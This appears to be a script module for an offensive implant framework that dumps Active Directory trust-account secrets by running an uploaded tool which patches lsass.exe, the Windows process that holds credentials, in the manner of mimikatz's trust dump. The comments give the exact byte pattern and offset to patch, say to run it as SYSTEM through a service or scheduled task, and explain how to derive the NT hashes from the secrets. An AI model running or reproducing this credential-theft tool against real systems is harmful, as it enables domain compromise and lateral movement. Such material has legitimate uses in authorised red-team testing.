// cred_trust_dump.rhai - LSA trust-key dump (mimikatz lsadump::trust /patch equivalent)
//
// Reproduces mimikatz's /patch flow in plain C:
// 1. Finds lsass.exe, locates lsadb.dll, patches the byte at the
// QueryInfoTrustedDomain "not supported" check (pattern BB 03 00 00 C0 E9,
// off -11 -> 0xEB) inside lsass
// 2. LsaQueryTrustedDomainInfoByName(TrustedDomainAuthInformation) now
// succeeds and returns each trust's TRUST_AUTH_TYPE_CLEAR secrets
// MD4(clear secret) == the trust account's NT hash (e.g. STAGING$@MGMT).
//
// REQUIRES: SYSTEM. Run via a SYSTEM service (svc / scheduled task) - a DA
// token is NOT enough (lsass patch needs SeDebugPrivilege as SYSTEM for
// PPL-free lsass; on PPL-hardened hosts this fails honestly).
//
// Usage: args[0] = on-host path to trustpatch.exe (upload first).

if !internal_env("SystemRoot").contains("Windows") {
    return "ERROR: Windows-only extension";
}
if !internal_is_elevated() {
    return "ERROR: elevation required (SYSTEM service context recommended)";
}
if args.len() < 1 || args[0] == "" {
    return "ERROR: pass the on-host path to trustpatch.exe as arg0 (upload first)";
}
let tool = args[0];
if !internal_exists(tool) {
    return "ERROR: tool not found at " + tool;
}
let out = exec_os_timeout("\"" + tool + "\"", 60);
if out == "" {
    return "ERROR: no output (lsass protected/PPL, or patch pattern mismatch - check debug log)";
}
return "trust dump OK:\n" + out + "\n(MD4 of each TRUST_AUTH_TYPE_CLEAR secret = the trust account NT hash)";
